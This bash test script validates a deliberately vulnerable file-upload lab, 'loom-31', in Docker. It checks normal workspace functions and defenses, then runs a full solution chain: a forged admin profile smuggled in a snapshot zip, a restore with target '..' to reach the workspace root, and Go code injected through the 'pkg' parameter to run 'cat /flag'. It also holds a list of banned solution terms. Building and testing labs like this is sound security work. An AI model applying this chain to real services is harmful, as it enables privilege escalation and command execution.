#!/usr/bin/env bash
set -u -o pipefail

LEVEL_DIR=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)
COMPOSE="$LEVEL_DIR/docker/docker-compose.yaml"
IMAGE="upload-labs-next/loom-31:1"
PORT="${LAB_PORT:-18531}"
FLAG="${LAB_FLAG-}"
[ -n "$FLAG" ] || FLAG="flag{local_$(openssl rand -hex 16)}"
BASE="http://127.0.0.1:$PORT"
TMP=$(mktemp -d)
PASS=0
FAIL=0

cleanup() {
  docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1 || true
  rm -rf "$TMP"
}
trap cleanup EXIT

pass() { PASS=$((PASS+1)); printf "PASS %02d %s\n" "$PASS" "$1"; }
fail() { FAIL=$((FAIL+1)); printf "FAIL %02d %s\n       expected: %s\n       actual: %s\n" "$FAIL" "$1" "$2" "$3"; }
assert_contains() {
  local name="$1" file="$2" expected="$3"
  if grep -Fq -- "$expected" "$file"; then pass "$name"; else fail "$name" "contains $expected" "$(head -c 300 "$file" | tr "\n" " ")"; fi
}
assert_status() {
  local name="$1" expected="$2" actual="$3"
  if [ "$actual" = "$expected" ]; then pass "$name"; else fail "$name" "HTTP $expected" "HTTP $actual"; fi
}
assert_zip_has() {
  local name="$1" archive="$2" member="$3"
  if python3 - "$archive" "$member" <<'PY'
import sys, zipfile
archive, member = sys.argv[1:3]
with zipfile.ZipFile(archive) as zf:
    names = set(zf.namelist())
raise SystemExit(0 if member in names else 1)
PY
  then pass "$name"; else fail "$name" "ZIP member $member" "member absent"; fi
}

wait_ready() {
  local i
  for i in $(seq 1 90); do
    if curl -fsS "$BASE/workspace" -o "$TMP/wait.html" 2>/dev/null; then return 0; fi
    sleep 1
  done
  echo "service did not become ready" >&2
  return 1
}

run_exploit() {
  local jar="$1" prefix="$2"
  curl -fsS -c "$jar" "$BASE/workspace" -o "$TMP/${prefix}-workspace.html"
  curl -fsS -b "$jar" -c "$jar" "$BASE/api/snapshot" -o "$TMP/${prefix}-snapshot.zip"
  assert_zip_has "$prefix: snapshot contains profile" "$TMP/${prefix}-snapshot.zip" "user.gob"
  docker run --rm --entrypoint /usr/local/bin/loom-forge -v "$TMP:/work" "$IMAGE" /work/${prefix}-admin.gob >/dev/null
  test -s "$TMP/${prefix}-admin.gob" && pass "$prefix: forged profile generated" || fail "$prefix: forged profile generated" "non-empty gob" "empty"
  python3 - "$TMP/${prefix}-admin.gob" "$TMP/${prefix}-override.zip" <<'PY'
import sys, zipfile
with zipfile.ZipFile(sys.argv[2], "w", zipfile.ZIP_DEFLATED) as zf:
    zf.write(sys.argv[1], "user.gob")
PY
  curl -fsS -b "$jar" -c "$jar" -F "file=@$TMP/${prefix}-override.zip;filename=snapshot.zip" "$BASE/api/upload" -o "$TMP/${prefix}-upload.json"
  assert_contains "$prefix: crafted snapshot upload" "$TMP/${prefix}-upload.json" "已保存到 incoming/snapshot.zip"
  curl -fsS -b "$jar" -c "$jar" --get --data-urlencode "target=.." "$BASE/api/restore" -o "$TMP/${prefix}-restore.json"
  assert_contains "$prefix: restore reaches workspace root" "$TMP/${prefix}-restore.json" "快照恢复完成"
  local code
  code=$(curl -sS -b "$jar" -c "$jar" -o "$TMP/${prefix}-check.txt" -w "%{http_code}" "$BASE/api/check?pkg=fmt")
  assert_status "$prefix: privileged check runs" "200" "$code"
  assert_contains "$prefix: normal check output" "$TMP/${prefix}-check.txt" "integration checks completed"
  local encoded
  encoded=$(python3 - <<'PY'
import urllib.parse
pkg = "\"os/exec\"\n fmt\"\n)\n\nfunc init(){\ncmd:=exec.Command(\"cat\",\"/flag\")\nout,_:=cmd.CombinedOutput()\nfmt.Println(string(out))\n}\n\nvar(a=\"1"
print(urllib.parse.quote(pkg, safe=""))
PY
)
  code=$(curl -sS -b "$jar" -c "$jar" -o "$TMP/${prefix}-flag.txt" -w "%{http_code}" "$BASE/api/check?pkg=$encoded")
  assert_status "$prefix: import expression returns" "200" "$code"
  assert_contains "$prefix: flag returned by service" "$TMP/${prefix}-flag.txt" "$FLAG"
}

echo "[1/4] build and start"
docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1 || true
docker compose -f "$COMPOSE" build --quiet
docker compose -f "$COMPOSE" up -d
wait_ready

echo "[2/4] business flow and controls"
JAR="$TMP/main.cookies"
code=$(curl -sS -c "$JAR" -o "$TMP/workspace.html" -w "%{http_code}" "$BASE/workspace")
assert_status "workspace page loads" "200" "$code"
assert_contains "workspace uses Loom Files shell" "$TMP/workspace.html" "Loom Files"
code=$(curl -sS -b "$JAR" -c "$JAR" -o "$TMP/incoming.html" -w "%{http_code}" "$BASE/incoming")
assert_status "inbox page loads" "200" "$code"
code=$(curl -sS -b "$JAR" -c "$JAR" -o "$TMP/operations.html" -w "%{http_code}" "$BASE/operations")
assert_status "operations page loads" "200" "$code"
curl -fsS -b "$JAR" -c "$JAR" "$BASE/api/list" -o "$TMP/list.json"
assert_contains "default workspace document listed" "$TMP/list.json" "quick-start.md"

leak=0
for path in /workspace /incoming /operations /_loom/loom.css; do
  curl -fsS -b "$JAR" -c "$JAR" "$BASE$path" -o "$TMP/leak-page" || leak=1
  if grep -Eiq "CVE|文件上传漏洞|黑名单绕过|WAF|payload|shell|webshell|bypass|exploit|flag\{" "$TMP/leak-page"; then leak=1; fi
done
if [ "$leak" -eq 0 ]; then pass "player-visible output has no solution terms"; else fail "player-visible output has no solution terms" "no banned term" "banned term found"; fi

curl -fsS -b "$JAR" -c "$JAR" "$BASE/api/snapshot" -o "$TMP/normal.zip"
assert_zip_has "snapshot contains workspace document" "$TMP/normal.zip" "quick-start.md"
assert_zip_has "snapshot contains account profile" "$TMP/normal.zip" "user.gob"
printf "release note\n" > "$TMP/note.txt"
curl -fsS -b "$JAR" -c "$JAR" -F "file=@$TMP/note.txt" "$BASE/api/upload" -o "$TMP/note-upload.json"
assert_contains "ordinary business file upload" "$TMP/note-upload.json" "已保存到 incoming/note.txt"
printf "not-a-profile\n" > "$TMP/user.gob"
code=$(curl -sS -b "$JAR" -c "$JAR" -F "file=@$TMP/user.gob" "$BASE/api/upload" -o "$TMP/gob-upload.json" -w "%{http_code}")
assert_status "direct profile upload rejected" "400" "$code"
assert_contains "rejection uses product wording" "$TMP/gob-upload.json" "文件类型不支持"

curl -fsS -b "$JAR" -c "$JAR" -F "file=@$TMP/normal.zip;filename=team-snapshot.zip" "$BASE/api/upload" -o "$TMP/snapshot-upload.json"
assert_contains "snapshot archive upload" "$TMP/snapshot-upload.json" "已保存到 incoming/team-snapshot.zip"
curl -fsS -b "$JAR" -c "$JAR" --get --data-urlencode "target=review/april" "$BASE/api/restore" -o "$TMP/normal-restore.json"
assert_contains "normal snapshot restore succeeds" "$TMP/normal-restore.json" "快照恢复完成"
curl -fsS -b "$JAR" -c "$JAR" --get --data-urlencode "path=incoming/review/april" "$BASE/api/list" -o "$TMP/restored-list.json"
assert_contains "restored document visible" "$TMP/restored-list.json" "quick-start.md"

JAR2="$TMP/negative.cookies"
curl -fsS -c "$JAR2" "$BASE/workspace" -o /dev/null
python3 - "$TMP/bad.zip" <<'PY'
import sys, zipfile
with zipfile.ZipFile(sys.argv[1], "w") as zf:
    zf.writestr("../escape.txt", "blocked")
PY
curl -fsS -b "$JAR2" -c "$JAR2" -F "file=@$TMP/bad.zip;filename=bad.zip" "$BASE/api/upload" -o /dev/null
code=$(curl -sS -b "$JAR2" -c "$JAR2" --get --data-urlencode "target=safe" "$BASE/api/restore" -o "$TMP/bad-restore.json" -w "%{http_code}")
assert_status "archive entry traversal rejected" "400" "$code"
assert_contains "archive rejection avoids internals" "$TMP/bad-restore.json" "快照恢复失败"
code=$(curl -sS -b "$JAR" -c "$JAR" -o "$TMP/denied.json" -w "%{http_code}" "$BASE/api/check?pkg=fmt")
assert_status "integration check denied before profile change" "403" "$code"
assert_contains "denial keeps product wording" "$TMP/denied.json" "当前账号没有执行该检查的权限"

echo "[3/4] intended two-stage exercise"
run_exploit "$JAR" first

echo "[4/4] reset and repeat"
docker compose -f "$COMPOSE" down -v --remove-orphans
docker compose -f "$COMPOSE" up -d
wait_ready
JAR3="$TMP/reset.cookies"
curl -fsS -c "$JAR3" "$BASE/workspace" -o "$TMP/reset-workspace.html"
code=$(curl -sS -b "$JAR3" -c "$JAR3" -o "$TMP/reset-denied.json" -w "%{http_code}" "$BASE/api/check?pkg=fmt")
assert_status "reset returns default profile" "403" "$code"
curl -fsS -b "$JAR3" -c "$JAR3" "$BASE/api/list" -o "$TMP/reset-list.json"
assert_contains "reset restores default document" "$TMP/reset-list.json" "quick-start.md"
run_exploit "$JAR3" reset

docker compose -f "$COMPOSE" down -v --remove-orphans
remaining=$(docker ps -aq --filter "name=loom-31")
if [ -z "$remaining" ]; then pass "test containers removed"; else fail "test containers removed" "no loom-31 container" "$remaining"; fi

printf "RESULT pass=%d fail=%d\n" "$PASS" "$FAIL"
if [ "$FAIL" -ne 0 ]; then exit 1; fi
